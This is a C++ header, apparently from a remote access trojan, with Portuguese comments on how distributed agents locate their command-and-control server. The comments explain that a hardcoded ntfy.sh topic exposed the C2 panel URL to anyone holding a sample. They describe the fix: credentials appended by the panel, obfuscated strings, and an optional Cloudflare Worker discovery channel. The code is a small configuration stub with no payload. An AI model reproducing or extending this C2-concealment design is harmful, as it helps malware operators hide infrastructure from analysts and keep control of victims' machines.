#ifndef AGENT_DEFAULTS_H
#define AGENT_DEFAULTS_H

#include <string>

#include "obfuscate.h"

// Configuracao de rendezvous compilada nos agentes distribuidos.
//
// Mudou de desenho: nada de topico ou token fixo no binario.
//
// Antes, o topico do ntfy era uma constante dentro do EXE. Com um unico sample
// na mao, qualquer pessoa fazia GET https://ntfy.sh/<topico>/json e recebia a
// URL do painel - descoberta de C2 em uma chamada, sem tocar no alvo.
//
// Agora:
//   * o EXE de assinante carrega URL e token anexados pelo painel (/x), entao
//     nao precisa de rendezvous nenhum para operar;
//   * o canal publico so existe se o build definir RAT_RENDEZVOUS_TOPIC, uma
//     vez por tenant, e nunca como valor padrao;
//   * sem canal, o agente simplesmente nao descobre servidor: ele espera a
//     configuracao que veio anexada em vez de anunciar a operacao na internet.

inline std::wstring default_agent_server() {
    return OBW(L"rendezvous");
}

// Vazio de proposito: identifica "sem credencial compilada". O build de
// assinante preenche por /x (config anexada), nao por constante no codigo.
inline std::wstring default_agent_token() {
    return std::wstring();
}

inline std::wstring rendezvous_topic() {
#ifdef RAT_RENDEZVOUS_TOPIC
    return OBW(RAT_RENDEZVOUS_TOPIC);
#else
    return std::wstring();
#endif
}

// URL fixa do Worker (ex: https://2players.SEU-SUB.workers.dev). Canal de
// descoberta sem ntfy. Vazio = sem descoberta; o EXE de assinante traz a URL.
inline std::wstring default_sync_url() {
    return std::wstring();
}

#endif
